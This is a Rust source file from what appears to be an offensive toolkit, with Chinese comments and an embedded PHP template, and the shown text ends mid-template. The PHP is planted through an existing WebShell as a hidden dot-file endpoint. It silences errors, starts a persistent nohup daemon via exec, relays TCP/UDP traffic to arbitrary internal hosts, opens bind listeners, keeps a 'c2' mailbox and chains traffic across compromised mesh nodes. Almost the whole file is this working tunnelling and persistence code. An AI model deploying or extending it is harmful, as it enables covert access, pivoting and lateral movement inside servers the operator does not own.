//! P5 真实 WebShell 隧道载体（PHP，DualChannel：上行短 POST + 下行流式长拉取）。
//!
//! 设计要点（与 `docs/15` 对应）：
//! - **端点部署**：把自包含 PHP 隧道端点写入目标目录（`.dsw_t_<随机>.php`），
//!   令牌只以 SHA-256 哈希形式嵌入载荷；端点位于 WebShell 同目录，URL 直接从
//!   Shell endpoint 派生。
//! - **帧交换**：客户端出站帧通过 `?op=push` 原样追加到目标临时队列文件；服务端
//!   通过 `?op=pull` 长连接流式输出帧（`X-Accel-Buffering: no` + 逐帧 flush）。
//!   上行与下行分离，适配 PHP-FPM / 内置服务器这类同步短生命周期 SAPI。
//! - **服务端多路复用**：PHP 端解析 `Frame`（24 字节头），按 `OPEN` 帧载荷里的
//!   `host:port` 建立 `stream_socket_client` TCP 连接，在 `stream_select` 循环里把
//!   `DATA` / `WINDOW_UPDATE` / `HALF_CLOSE` / `RESET` 映射到目标 socket 读写，
//!   受每流发送窗口约束；本端 `MuxEngine` 消费返回帧，形成真实数据面。
//! - **能力探测**：`?op=probe_stream` 分两次 flush（间隔 150ms）；客户端按两次
//!   数据到达的时间差判断反代是否强制缓冲，交给 [`super::carrier::select_carrier`]
//!   得出 `DualChannel` / `ShortPoll`。
//!
//! 已知边界：PHP 同步 SAPI 无法在 HTTP 请求结束后保留目标 socket，因此单条 pull
//! 长连接的生命周期（默认/上限 30s）即当前载体窗口；到期后 PHP 端关闭 socket，客户端
//! 需用新流重新建连。真正的跨请求常驻需要 Swoole/Workerman 或目标侧常驻进程。

use std::io::{self, Read};
use std::sync::Arc;
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::mpsc;
use std::thread;
use std::time::{Duration, Instant};

use base64::Engine as _;
use reqwest::blocking::Response;
use serde::Serialize;
use serde_json::Value;

use dosword_sdk::domain::AppSettings;
use dosword_sdk::{Protocol, SessionState};

use super::carrier::{CarrierDecision, CarrierMode, CarrierProbe};
pub use super::endpoints::TunnelRuntime;
use super::frame::{FRAME_HEADER_LEN, Frame, read_frame};
use super::mux::{MuxConfig, MuxEngine, MuxEvent, Role, SendOutcome};

/// 鉴权头：值 = 部署时生成的随机令牌。
pub const TUNNEL_TOKEN_HEADER: &str = "X-DSW-Tunnel-Token";
/// 单次 `push` 请求体上限（与 PHP 端点保持一致）。
pub const MAX_PUSH_BYTES: usize = 1024 * 1024;
/// `pull` 单次最长流式窗口（毫秒）。
pub const MAX_PULL_WINDOW_MS: u64 = 30_000;
/// 默认 `pull` 流式窗口（毫秒）。
pub const DEFAULT_PULL_WINDOW_MS: u64 = 15_000;
/// ShortPoll 降级时每次短轮询的拉取窗口（毫秒）。
pub const SHORT_POLL_WINDOW_MS: u64 = 300;
/// 常驻 HTTP 载体主动 Connection Rollover 的默认间隔（毫秒；0 关闭）。
pub const DEFAULT_ROLLOVER_INTERVAL_MS: u64 = 5_000;
/// 主动 Rollover 间隔下限（毫秒）。
pub const MIN_ROLLOVER_INTERVAL_MS: u64 = 200;

const PHP_TUNNEL_TEMPLATE: &str = r##"<?php
@ini_set('display_errors','0');@error_reporting(0);@set_time_limit(0);
function dsw_qwrite($path,$data){$fp=@fopen($path,'ab');if(!$fp)return false;if(!@flock($fp,LOCK_EX)){@fclose($fp);return false;}$n=0;$len=strlen($data);while($n<$len){$w=@fwrite($fp,substr($data,$n));if($w===false||$w===0)break;$n+=$w;}@fflush($fp);@flock($fp,LOCK_UN);@fclose($fp);return $n===$len;}
function dsw_qtake($path){$fp=@fopen($path,'c+b');if(!$fp)return '';if(!@flock($fp,LOCK_EX)){@fclose($fp);return '';}@rewind($fp);$data=@stream_get_contents($fp);@ftruncate($fp,0);@fflush($fp);@flock($fp,LOCK_UN);@fclose($fp);return is_string($data)?$data:'';}
function dsw_enc($tid,$type,$sid,$seq,$payload){return chr(1).chr($type).chr(0).chr(0).$tid.pack('NNN',$sid,$seq,strlen($payload)).$payload;}
function dsw_bind_record($tag,$payload){return chr($tag).pack('N',strlen($payload)).$payload;}
function dsw_bind_present(&$st){if(!empty($st['bind']) && !empty($st['listening']) && $st['presented']===null && !empty($st['pending'])){$first=array_key_first($st['pending']);$st['presented']=$first;$st['emit'].=dsw_bind_record(2,$first.' '.$st['pending'][$first]['peer']);}}
function dsw_c2_load($base){$state=null;$raw=@file_get_contents($base.'.mailbox');if(is_string($raw))$state=@json_decode($raw,true);$next=1;$msgs=array();if(is_array($state)){if(isset($state['next']))$next=max(1,(int)$state['next']);if(isset($state['messages'])&&is_array($state['messages'])){foreach($state['messages'] as $m){if(!is_array($m)||!isset($m['id'],$m['ts'],$m['data']))continue;$msgs[]=array('id'=>(int)$m['id'],'ts'=>(int)$m['ts'],'data'=>(string)$m['data']);}}}$now=time();$kept=array();$bytes=0;foreach($msgs as $m){if($now-$m['ts']>300)continue;$kept[]=$m;$bytes+=(int)(strlen($m['data'])*3/4);}while(count($kept)>64 || $bytes>1048576){$old=array_shift($kept);$bytes-=(int)(strlen($old['data'])*3/4);}return array($next,$kept);}
function dsw_c2_save($base,$next,$msgs){$json=@json_encode(array('next'=>$next,'messages'=>$msgs));if($json===false)return false;$tmp=$base.'.mailbox.tmp';if(@file_put_contents($tmp,$json,LOCK_EX)===false)return false;return @rename($tmp,$base.'.mailbox');}
function dsw_flush_out(&$out){if($out==='')return;echo $out;$out='';@flush();}
function dsw_php_cli(){
  $cands=array();
  if(defined('PHP_BINARY') && PHP_BINARY!==''){
    $b=strtolower(basename(PHP_BINARY));
    if(strpos($b,'fpm')===false && strpos($b,'cgi')===false) $cands[]=PHP_BINARY;
  }
  if(defined('PHP_BINDIR')) $cands[]=rtrim(PHP_BINDIR,'/\\').DIRECTORY_SEPARATOR.'php';
  $cands[]='/usr/bin/php'; $cands[]='/usr/local/bin/php';
  foreach($cands as $c){ if($c!=='' && @is_file($c) && @is_executable($c)) return $c; }
  return '';
}
function dsw_daemon_info($base){
  $file=$base.'.daemon';
  if(!@is_file($file)) return null;
  $raw=@file_get_contents($file);
  if($raw===false) return null;
  $info=@json_decode($raw,true);
  if(!is_array($info) || empty($info['port']) || empty($info['token'])) return null;
  return $info;
}
function dsw_daemon_probe($info){
  $sock=@stream_socket_client('tcp://127.0.0.1:'.(int)$info['port'],$en,$es,0.3);
  if(!$sock) return false;
  @stream_set_timeout($sock,1);
  @fwrite($sock,"PING ".$info['token']."\n");
  $line=@fgets($sock,128);
  @fclose($sock);
  return is_string($line) && trim($line)==='PONG';
}
function dsw_ensure_daemon($base){
  $lock=@fopen($base.'.daemon.lock','c');
  if($lock) @flock($lock,LOCK_EX);
  $info=dsw_daemon_info($base);
  if($info && dsw_daemon_probe($info)){
    if($lock){@flock($lock,LOCK_UN);@fclose($lock);}
    return array('ok'=>true,'persistent'=>true,'fresh'=>false);
  }
  @unlink($base.'.daemon');
  if(!function_exists('exec')){
    if($lock){@flock($lock,LOCK_UN);@fclose($lock);}
    return array('ok'=>false,'error'=>'exec disabled');
  }
  $php=dsw_php_cli();
  if($php===''){
    if($lock){@flock($lock,LOCK_UN);@fclose($lock);}
    return array('ok'=>false,'error'=>'php cli not found');
  }
  $cmd='nohup '.escapeshellarg($php).' '.escapeshellarg(__FILE__).' daemon '.escapeshellarg($base).' >/dev/null 2>&1 & echo $!';
  $out=array();$code=0;@exec($cmd,$out,$code);
  for($i=0;$i<60;$i++){
    usleep(50000);
    $info=dsw_daemon_info($base);
    if($info && dsw_daemon_probe($info)){
      if($lock){@flock($lock,LOCK_UN);@fclose($lock);}
      return array('ok'=>true,'persistent'=>true,'fresh'=>true);
    }
  }
  if($lock){@flock($lock,LOCK_UN);@fclose($lock);}
  return array('ok'=>false,'error'=>'daemon start timeout');
}
function dsw_daemon_main($base){
  @ini_set('display_errors','0');@error_reporting(0);@set_time_limit(0);
  $stop_file=$base.'.daemon.stop';
  @unlink($stop_file);
  $server=@stream_socket_server('tcp://127.0.0.1:0',$errno,$errstr,STREAM_SERVER_BIND|STREAM_SERVER_LISTEN);
  if(!$server) return;
  @stream_set_blocking($server,false);
  $name=(string)@stream_socket_get_name($server,false);
  $port=(int)substr($name,strrpos($name,':')+1);
  $token=bin2hex(random_bytes(16));
  $tmp=$base.'.daemon.tmp';
  @file_put_contents($tmp,json_encode(array('pid'=>getmypid(),'port'=>$port,'token'=>$token,'started'=>time())),LOCK_EX);
  @chmod($tmp,0600);
  @rename($tmp,$base.'.daemon');
  $streams=array();$inbuf='';$outbox='';$out_base=0;
  $puller=null;$pull_need_ok=false;$pull_ok_sent=0;$pull_sent=0;
  $pending=array();$last_activity=microtime(true);
  while(true){
    if(@file_exists($stop_file)) break;
    $now=microtime(true);
    foreach(array_keys($streams) as $sid){
      if(empty($streams[$sid]['bind']) || empty($streams[$sid]['listening']) || empty($streams[$sid]['pending'])) continue;
      $limit=(int)$streams[$sid]['candidate_timeout_ms'];
      if($limit<=0) continue;
      $pruned=false;
      foreach($streams[$sid]['pending'] as $cid=>$bp){
        if(($now-$bp['at'])*1000 < $limit) continue;
        @fclose($bp['sock']);
        unset($streams[$sid]['pending'][$cid]);
        if($streams[$sid]['presented']===$cid)$streams[$sid]['presented']=null;
        $pruned=true;
      }
      if($pruned){dsw_bind_present($streams[$sid]);$last_activity=$now;}
    }
    $data=dsw_qtake($base.'.q');
    if($data!=='') $last_activity=microtime(true);
    if($inbuf!==''){$data=$inbuf.$data;$inbuf='';}
    $off=0;$len=strlen($data);
    while($len-$off>=24){
      if(ord($data[$off])!==1){$off=$len;break;}
      $type=ord($data[$off+1]);
      $tid=substr($data,$off+4,8);
      $h=unpack('Nsid/Nseq/Nplen',substr($data,$off+12,12));
      $plen=$h['plen'];
      if($plen>65536 || $off+24+$plen>$len) break;
      $payload=substr($data,$off+24,$plen);
      $off+=24+$plen;
      $sid=$h['sid'];
      if($type===7){$outbox.=dsw_enc($tid,7,0,0,'');continue;}
      if($type===1){
        if(isset($streams[$sid]) || $plen<4){$outbox.=dsw_enc($tid,6,$sid,0,'');continue;}
        $pw=unpack('N',substr($payload,0,4))[1];
        $target=trim(substr($payload,4));
        if($target==='' || preg_match('/[\s\x00-\x1f]/',$target)){$outbox.=dsw_enc($tid,6,$sid,0,'');continue;}
        if(substr($target,0,5)==='bind:'){
          $spec=substr($target,5);
          $max_pending=8;
          $candidate_timeout_ms=30000;
          if(strpos($spec,'|')!==false){
            $fields=explode('|',$spec);
            $spec=$fields[0];
            if(isset($fields[1]) && preg_match('/^\d+$/',$fields[1]))$max_pending=(int)$fields[1];
            if(isset($fields[2]) && preg_match('/^\d+$/',$fields[2]))$candidate_timeout_ms=(int)$fields[2];
          } else {
            $last_colon=strrpos($spec,':');
            if($last_colon!==false){
              $tail=substr($spec,$last_colon+1);
              if(preg_match('/^\d+$/',$tail)){$max_pending=(int)$tail;$spec=substr($spec,0,$last_colon);}
            }
          }
          if($max_pending<1)$max_pending=1;
          if($max_pending>64)$max_pending=64;
          if($candidate_timeout_ms<0)$candidate_timeout_ms=0;
          if($spec===''){$outbox.=dsw_enc($tid,6,$sid,0,'');continue;}
          $errno2=0;$errstr2='';
          $srv=@stream_socket_server('tcp://'.$spec,$errno2,$errstr2,STREAM_SERVER_BIND|STREAM_SERVER_LISTEN);
          if(!$srv){$outbox.=dsw_enc($tid,6,$sid,0,'');continue;}
          @stream_set_blocking($srv,false);
          $bound=(string)@stream_socket_get_name($srv,false);
          if(strpos($bound,'0.0.0.0:')===0 || strpos($bound,'[::]:')===0){
            $portPart=substr($bound,strrpos($bound,':')+1);
            $ip=@gethostbyname(gethostname());
            if(!filter_var($ip,FILTER_VALIDATE_IP))$ip='127.0.0.1';
            $bound=$ip.':'.$portPart;
          }
          $streams[$sid]=array('sock'=>$srv,'tid'=>$tid,'seq'=>0,'send_window'=>$pw,'out'=>'','client_fin'=>false,'target_fin'=>false,'shut'=>false,'udp'=>false,'inbuf'=>'','emit'=>dsw_bind_record(1,$bound),'bind'=>true,'listening'=>true,'peer'=>'','pending'=>array(),'presented'=>null,'next_cid'=>1,'max_pending'=>$max_pending,'candidate_timeout_ms'=>$candidate_timeout_ms,'bind_ctrl'=>'');
          $outbox.=dsw_enc($tid,2,$sid,0,pack('N',262144));
          continue;
        }
        $udp=(substr($target,0,4)==='udp:');
        $conn=$udp?substr($target,4):$target;
        if($conn===''){$outbox.=dsw_enc($tid,6,$sid,0,'');continue;}
        $errno2=0;$errstr2='';
        $sock=@stream_socket_client(($udp?'udp://':'tcp://').$conn,$errno2,$errstr2,5.0,STREAM_CLIENT_CONNECT);
        if(!$sock){$outbox.=dsw_enc($tid,6,$sid,0,'');continue;}
        @stream_set_blocking($sock,false);
        $streams[$sid]=array('sock'=>$sock,'tid'=>$tid,'seq'=>0,'send_window'=>$pw,'out'=>'','client_fin'=>false,'target_fin'=>false,'shut'=>false,'udp'=>$udp,'inbuf'=>'','emit'=>'','bind'=>false,'listening'=>false,'peer'=>'');
        $outbox.=dsw_enc($tid,2,$sid,0,pack('N',262144));
        continue;
      }
      if(!isset($streams[$sid])) continue;
      if($type===3){
        if($streams[$sid]['udp']){
          $streams[$sid]['inbuf'].=$payload;
          while(isset($streams[$sid]) && strlen($streams[$sid]['inbuf'])>=4){
            $ulen=unpack('N',substr($streams[$sid]['inbuf'],0,4))[1];
            if($ulen>65507){$outbox.=dsw_enc($streams[$sid]['tid'],6,$sid,0,'');@fclose($streams[$sid]['sock']);unset($streams[$sid]);break;}
            if(strlen($streams[$sid]['inbuf'])<4+$ulen) break;
            $dgram=substr($streams[$sid]['inbuf'],4,$ulen);
            $streams[$sid]['inbuf']=substr($streams[$sid]['inbuf'],4+$ulen);
            @fwrite($streams[$sid]['sock'],$dgram);
          }
        } elseif(!empty($streams[$sid]['bind']) && $streams[$sid]['listening']){
          $streams[$sid]['bind_ctrl'].=$payload;
          while(isset($streams[$sid]) && $streams[$sid]['listening'] && strlen($streams[$sid]['bind_ctrl'])>=5){
            $tag=ord($streams[$sid]['bind_ctrl'][0]);
            $clen=unpack('N',substr($streams[$sid]['bind_ctrl'],1,4))[1];
            if($clen>1024){
              $outbox.=dsw_enc($streams[$sid]['tid'],6,$sid,0,'');
              foreach($streams[$sid]['pending'] as $bp)@fclose($bp['sock']);
              @fclose($streams[$sid]['sock']);unset($streams[$sid]);break;
            }
            if(strlen($streams[$sid]['bind_ctrl'])<5+$clen) break;
            $ctrl=substr($streams[$sid]['bind_ctrl'],5,$clen);
            $streams[$sid]['bind_ctrl']=substr($streams[$sid]['bind_ctrl'],5+$clen);
            if($tag===1 && $clen===4){
              $cid=unpack('N',$ctrl)[1];
              if(!isset($streams[$sid]['pending'][$cid])){
                $outbox.=dsw_enc($streams[$sid]['tid'],6,$sid,0,'');
                foreach($streams[$sid]['pending'] as $bp)@fclose($bp['sock']);
                @fclose($streams[$sid]['sock']);unset($streams[$sid]);break;
              }
              $psock=$streams[$sid]['pending'][$cid]['sock'];
              foreach($streams[$sid]['pending'] as $k=>$bp){if($k!==$cid)@fclose($bp['sock']);}
              $streams[$sid]['pending']=array();
              $streams[$sid]['presented']=null;
              @fclose($streams[$sid]['sock']);
              $streams[$sid]['sock']=$psock;
              $streams[$sid]['listening']=false;
              if($streams[$sid]['bind_ctrl']!==''){$streams[$sid]['out'].=$streams[$sid]['bind_ctrl'];$streams[$sid]['bind_ctrl']='';}
              $last_activity=microtime(true);
            } elseif($tag===2 && $clen===4){
              $cid=unpack('N',$ctrl)[1];
              if($streams[$sid]['presented']===$cid)$streams[$sid]['presented']=null;
              if(isset($streams[$sid]['pending'][$cid])){@fclose($streams[$sid]['pending'][$cid]['sock']);unset($streams[$sid]['pending'][$cid]);}
              $last_activity=microtime(true);
            } else {
              $outbox.=dsw_enc($streams[$sid]['tid'],6,$sid,0,'');
              foreach($streams[$sid]['pending'] as $bp)@fclose($bp['sock']);
              @fclose($streams[$sid]['sock']);unset($streams[$sid]);break;
            }
          }
          if(isset($streams[$sid]))dsw_bind_present($streams[$sid]);
        } else {
          $streams[$sid]['out'].=$payload;
        }
      }
      elseif($type===4){if($plen===4){$delta=unpack('N',$payload)[1];$streams[$sid]['send_window']+=$delta;}}
      elseif($type===5){if($streams[$sid]['udp']){@fclose($streams[$sid]['sock']);unset($streams[$sid]);}else{$streams[$sid]['client_fin']=true;}}
      elseif($type===6){if(!empty($streams[$sid]['pending'])){foreach($streams[$sid]['pending'] as $bp)@fclose($bp['sock']);}@fclose($streams[$sid]['sock']);unset($streams[$sid]);}
    }
    if($off<$len)$inbuf=substr($data,$off);
    foreach($streams as $sid=>$st){
      if(!isset($streams[$sid]) || $streams[$sid]['udp']) continue;
      if($streams[$sid]['bind'] && $streams[$sid]['listening']) continue;
      if($streams[$sid]['out']!==''){
        $n=@fwrite($streams[$sid]['sock'],$streams[$sid]['out']);
        if($n===false){$outbox.=dsw_enc($streams[$sid]['tid'],6,$sid,0,'');@fclose($streams[$sid]['sock']);unset($streams[$sid]);continue;}
        if($n>0)$streams[$sid]['out']=substr($streams[$sid]['out'],$n);
      }
      if($streams[$sid]['client_fin'] && $streams[$sid]['out']==='' && !$streams[$sid]['shut']){
        @stream_socket_shutdown($streams[$sid]['sock'],STREAM_SHUT_WR);
        $streams[$sid]['shut']=true;
      }
    }
    $read=array();$write=array();
    $read[]=$server;
    foreach($pending as $p){$read[]=$p['sock'];}
    foreach($streams as $sid=>$st){
      if($st['udp']){
        if($st['send_window']>0 && strlen($st['emit'])<262144)$read[]=$st['sock'];
      } elseif($st['bind']){
        if($st['listening']){
          if(count($st['pending'])<(int)$st['max_pending'])$read[]=$st['sock'];
        } else {
          if(!$st['target_fin'] && $st['send_window']>0)$read[]=$st['sock'];
          if($st['out']!=='')$write[]=$st['sock'];
        }
      } else {
        if(!$st['target_fin'] && $st['send_window']>0)$read[]=$st['sock'];
        if($st['out']!=='')$write[]=$st['sock'];
      }
    }
    if($puller){
      $read[]=$puller;
      if($pull_need_ok || $pull_sent<strlen($outbox))$write[]=$puller;
    }
    $except=null;
    $changed=@stream_select($read,$write,$except,0,20000);
    if($changed!==false && $changed>0){
      if(in_array($server,$read,true)){
        while(($conn=@stream_socket_accept($server,0))!==false){
          @stream_set_blocking($conn,false);
          $pending[]=array('sock'=>$conn,'buf'=>'');
        }
      }
      foreach($pending as $idx=>$p){
        if(!isset($pending[$idx])) continue;
        if(!in_array($p['sock'],$read,true)) continue;
        $chunk=@fread($p['sock'],512);
        if($chunk==='' || $chunk===false){
          if(@feof($p['sock'])){@fclose($p['sock']);unset($pending[$idx]);}
          continue;
        }
        $pending[$idx]['buf'].=$chunk;
        $nl=strpos($pending[$idx]['buf'],"\n");
        if($nl===false){
          if(strlen($pending[$idx]['buf'])>256){@fclose($p['sock']);unset($pending[$idx]);}
          continue;
        }
        $line=trim(substr($pending[$idx]['buf'],0,$nl));
        $sock=$pending[$idx]['sock'];unset($pending[$idx]);
        $parts=explode(' ',$line);
        if(count($parts)>=2 && $parts[0]==='PING'){
          if(hash_equals($token,$parts[1])){@stream_set_blocking($sock,true);@fwrite($sock,"PONG\n");}
          @fclose($sock);$last_activity=microtime(true);continue;
        }
        if(count($parts)>=3 && $parts[0]==='PULL'){
          if(!hash_equals($token,$parts[1]) || !preg_match('/^\d+$/',$parts[2])){@fwrite($sock,"ERR_AUTH\n");@fclose($sock);continue;}
          $cursor=(int)$parts[2];
          $end=$out_base+strlen($outbox);
          if($cursor<$out_base){@fwrite($sock,"ERR_STALE\n");@fclose($sock);continue;}
          if($cursor>$end){@fwrite($sock,"ERR_AHEAD\n");@fclose($sock);continue;}
          $cut=$cursor-$out_base;
          if($cut>0){$outbox=substr($outbox,$cut);$out_base=$cursor;}
          if($puller){@fclose($puller);}
          $puller=$sock;$pull_need_ok=true;$pull_ok_sent=0;$pull_sent=0;
          $last_activity=microtime(true);
          continue;
        }
        @fwrite($sock,"ERR_BAD\n");@fclose($sock);
      }
      if($puller && in_array($puller,$read,true)){
        $tmpread=@fread($puller,1024);
        if($tmpread==='' || $tmpread===false){
          if(@feof($puller)){@fclose($puller);$puller=null;$last_activity=microtime(true);}
        }
      }
      if($puller && in_array($puller,$write,true)){
        if($pull_need_ok){
          $n=@fwrite($puller,substr("OK\n",$pull_ok_sent));
          if($n===false){@fclose($puller);$puller=null;}
          elseif($n>0){$pull_ok_sent+=$n;if($pull_ok_sent>=3){$pull_need_ok=false;$pull_ok_sent=0;}}
        }
        if($puller && !$pull_need_ok && $pull_sent<strlen($outbox)){
          $n=@fwrite($puller,substr($outbox,$pull_sent));
          if($n===false){@fclose($puller);$puller=null;}
          elseif($n>0){$pull_sent+=$n;}
        }
      }
      foreach($read as $sock){
        if(!is_resource($sock)) continue;
        foreach($streams as $sid=>$st){
          if($st['sock']!==$sock) continue;
          if($st['udp']){
            $dgram=@fread($sock,65536);
            if(is_string($dgram) && $dgram!==''){
              $streams[$sid]['emit'].=pack('N',strlen($dgram)).$dgram;
            }
            break;
          }
          if($st['bind'] && $st['listening']){
            $accepted=false;
            while(count($streams[$sid]['pending'])<(int)$streams[$sid]['max_pending'] && ($conn=@stream_socket_accept($sock,0))!==false){
              @stream_set_blocking($conn,false);
              $peer=(string)@stream_socket_get_name($conn,true);
              if($peer==='')$peer='0.0.0.0:0';
              $cid=$streams[$sid]['next_cid']++;
              $streams[$sid]['pending'][$cid]=array('sock'=>$conn,'peer'=>$peer,'at'=>microtime(true));
              $accepted=true;
            }
            if($accepted){dsw_bind_present($streams[$sid]);$last_activity=microtime(true);}
            break;
          }
          $want=min(16384,$st['send_window']);
          $chunk=@fread($sock,$want);
          if($chunk==='' || $chunk===false){
            if(@feof($sock) && !$streams[$sid]['target_fin']){
              $outbox.=dsw_enc($streams[$sid]['tid'],5,$sid,$streams[$sid]['seq']++,'');
              $streams[$sid]['target_fin']=true;
            }
          } elseif(strlen($chunk)>0){
            $streams[$sid]['send_window']-=strlen($chunk);
            if($streams[$sid]['bind']) $streams[$sid]['emit'].=$chunk;
            else $outbox.=dsw_enc($streams[$sid]['tid'],3,$sid,$streams[$sid]['seq']++,$chunk);
          }
          break;
        }
      }
      foreach($write as $sock){
        if($sock===$puller || $sock===$server) continue;
        foreach($streams as $sid=>$st){
          if($st['sock']!==$sock) continue;
          if($streams[$sid]['bind'] && $streams[$sid]['listening']) break;
          if($streams[$sid]['out']!==''){
            $n=@fwrite($sock,$streams[$sid]['out']);
            if($n===false){$outbox.=dsw_enc($streams[$sid]['tid'],6,$sid,0,'');@fclose($sock);unset($streams[$sid]);}
            elseif($n>0)$streams[$sid]['out']=substr($streams[$sid]['out'],$n);
          }
          break;
        }
      }
      foreach($streams as $sid=>$st){
        if(!$st['udp'] && !($st['bind'] && $st['listening']) && $st['target_fin'] && $st['client_fin'] && $st['out']===''){
          @fclose($st['sock']);unset($streams[$sid]);
        }
      }
    }
    foreach($streams as $sid=>$st){
      if(!$st['udp'] && !$st['bind']) continue;
      while($streams[$sid]['send_window']>0 && strlen($streams[$sid]['emit'])>0){
        $take=min(16384,$streams[$sid]['send_window'],strlen($streams[$sid]['emit']));
        $chunk=substr($streams[$sid]['emit'],0,$take);
        $streams[$sid]['emit']=substr($streams[$sid]['emit'],$take);
        $streams[$sid]['send_window']-=$take;
        $outbox.=dsw_enc($streams[$sid]['tid'],3,$sid,$streams[$sid]['seq']++,$chunk);
      }
    }
    if(count($streams)===0 && $puller===null && count($pending)===0 && microtime(true)-$last_activity>300) break;
  }
  if($puller)@fclose($puller);
  foreach($pending as $p){@fclose($p['sock']);}
  foreach($streams as $st){if(!empty($st['pending'])){foreach($st['pending'] as $bp)@fclose($bp['sock']);}@fclose($st['sock']);}
  @fclose($server);
  $info=dsw_daemon_info($base);
  if($info && isset($info['pid']) && (int)$info['pid']===getmypid())@unlink($base.'.daemon');
  @unlink($stop_file);
}
function dsw_mesh_header_lines($sock){
  $status=0;$headers=array();
  $line=@fgets($sock,4096);
  if($line===false)return array(0,array());
  if(preg_match('#^HTTP/\S+\s+(\d{3})#',$line,$m))$status=(int)$m[1];
  while(($line=@fgets($sock,4096))!==false){
    $line=rtrim($line,"\r\n");
    if($line==='')break;
    $pos=strpos($line,':');
    if($pos===false)continue;
    $headers[]=array(trim(substr($line,0,$pos)),trim(substr($line,$pos+1)));
  }
  return array($status,$headers);
}
function dsw_mesh_forward($peer_url,$self,$secret,$owner){
  $p=@parse_url($peer_url);
  if(!is_array($p) || empty($p['host'])){header('X-DSW-Mesh-Node: '.$self);http_response_code(502);header('Content-Type: text/plain');echo 'MESH_PEER_UNAVAILABLE';return;}
  $scheme=isset($p['scheme'])?strtolower((string)$p['scheme']):'http';
  if($scheme!=='http' && $scheme!=='https'){header('X-DSW-Mesh-Node: '.$self);http_response_code(502);header('Content-Type: text/plain');echo 'MESH_PEER_UNAVAILABLE';return;}
  $host=(string)$p['host'];
  $port=isset($p['port'])?(int)$p['port']:($scheme==='https'?443:80);
  $path=isset($p['path'])&&$p['path']!==''?(string)$p['path']:'/';
  $q=isset($_SERVER['QUERY_STRING'])?(string)$_SERVER['QUERY_STRING']:'';
  $target=$path.($q!==''?'?'.$q:'');
  $method=isset($_SERVER['REQUEST_METHOD'])?strtoupper((string)$_SERVER['REQUEST_METHOD']):'GET';
  $body='';
  if($method==='POST'){$body=@file_get_contents('php://input');if($body===false)$body='';}
  $ts=(string)time();
  $sig=hash_hmac('sha256',$method."\n".$target."\n".$ts."\n".$self,$secret);
  $head=$method.' '.$target." HTTP/1.0\r\n";
  $host_header=strpos($host,':')!==false?'['.$host.']':$host;
  if(!($scheme==='http'&&$port===80) && !($scheme==='https'&&$port===443))$host_header.=':'.$port;
  $head.='Host: '.$host_header."\r\nConnection: close\r\n";
  $tok=isset($_SERVER['HTTP_X_DSW_TUNNEL_TOKEN'])?(string)$_SERVER['HTTP_X_DSW_TUNNEL_TOKEN']:'';
  if($tok!=='')$head.='X-DSW-Tunnel-Token: '.$tok."\r\n";
  $ct=isset($_SERVER['CONTENT_TYPE'])?(string)$_SERVER['CONTENT_TYPE']:'';
  if($ct!=='')$head.='Content-Type: '.str_replace(array("\r","\n"),'',$ct)."\r\n";
  $head.='X-DSW-Mesh-Node: '.$owner."\r\n";
  $head.='X-DSW-Mesh-From: '.$self."\r\n";
  $head.='X-DSW-Mesh-Ts: '.$ts."\r\n";
  $head.='X-DSW-Mesh-Sig: '.$sig."\r\n";
  $head.='Content-Length: '.strlen($body)."\r\n\r\n";
  $remote=($scheme==='https'?'ssl://':'').$host;
  $sock=@fsockopen($remote,$port,$errno,$errstr,5);
  if(!$sock){header('X-DSW-Mesh-Node: '.$self);http_response_code(502);header('Content-Type: text/plain');echo 'MESH_PEER_UNAVAILABLE';return;}
  stream_set_timeout($sock,30);
  @fwrite($sock,$head);
  if($body!==''){$off=0;$len=strlen($body);while($off<$len){$n=@fwrite($sock,substr($body,$off,65536));if($n===false||$n===0)break;$off+=$n;}}
  @fflush($sock);
  list($status,$headers)=dsw_mesh_header_lines($sock);
  if($status<=0){@fclose($sock);header('X-DSW-Mesh-Node: '.$self);http_response_code(502);header('Content-Type: text/plain');echo 'MESH_PEER_UNAVAILABLE';return;}
  @ini_set('output_buffering','0');@ini_set('zlib.output_compression','0');while(ob_get_level()>0){@ob_end_flush();}ob_implicit_flush(true);
  http_response_code($status);
  $chunked=false;$got_owner=false;
  foreach($headers as $h){
    $name=$h[0];$val=$h[1];$lower=strtolower($name);
    if(in_array($lower,array('connection','transfer-encoding','content-length','keep-alive','server','date','x-powered-by'),true)){
      if($lower==='transfer-encoding' && stripos($val,'chunked')!==false)$chunked=true;
      continue;
    }
    if($lower==='x-dsw-mesh-node')$got_owner=true;
    header($name.': '.$val,false);
  }
  if(!$got_owner)header('X-DSW-Mesh-Node: '.$owner);
  @flush();
  if($chunked){
    while(!feof($sock)){
      $line=@fgets($sock,512);if($line===false)break;
      $line=trim($line);if($line==='')continue;
      $parts=explode(';',$line);$size=hexdec(trim($parts[0]));
      if($size<=0){while(($line=@fgets($sock,512))!==false && trim($line)!==''){}break;}
      $left=$size;
      while($left>0 && !feof($sock)){
        $chunk=@fread($sock,min(8192,$left));
        if($chunk===false || $chunk==='')break;
        echo $chunk;@flush();$left-=strlen($chunk);
        if(connection_aborted())break 2;
      }
      @fread($sock,2);
    }
  }else{
    @stream_set_blocking($sock,false);
    while(!feof($sock)){
      $r=array($sock);$w=null;$e=null;
      $n=@stream_select($r,$w,$e,0,200000);
      if($n===false)break;
      if($n>0){
        $chunk=@fread($sock,8192);
        if($chunk===false || $chunk===''){
          if(@feof($sock))break;
          continue;
        }
        echo $chunk;@flush();
      }
      if(connection_aborted())break;
    }
  }
  @fclose($sock);
}
if(PHP_SAPI==='cli' && isset($argv[1]) && $argv[1]==='daemon'){dsw_daemon_main(isset($argv[2])?$argv[2]:'');exit;}
$dsw_tok_hash='__TOKEN_HASH__';
$dsw_tk=isset($_SERVER['HTTP_X_DSW_TUNNEL_TOKEN'])?(string)$_SERVER['HTTP_X_DSW_TUNNEL_TOKEN']:'';
if($dsw_tk==='' || !function_exists('hash_equals') || !hash_equals($dsw_tok_hash, hash('sha256', $dsw_tk))){http_response_code(403);echo 'AUTH_FAIL';exit;}
$dsw_op=isset($_GET['op'])?(string)$_GET['op']:'ping';
$dsw_base=rtrim(sys_get_temp_dir(),'/\\').DIRECTORY_SEPARATOR.'dsw_t_'.substr($dsw_tok_hash,0,24);
header('Cache-Control: no-store');header('X-Accel-Buffering: no');
$dsw_mesh_node=getenv('DSW_MESH_NODE');
$dsw_mesh_cfg=getenv('DSW_MESH_CONFIG');
if(is_string($dsw_mesh_node) && $dsw_mesh_node!=='' && is_string($dsw_mesh_cfg) && $dsw_mesh_cfg!=='' && @is_file($dsw_mesh_cfg)){
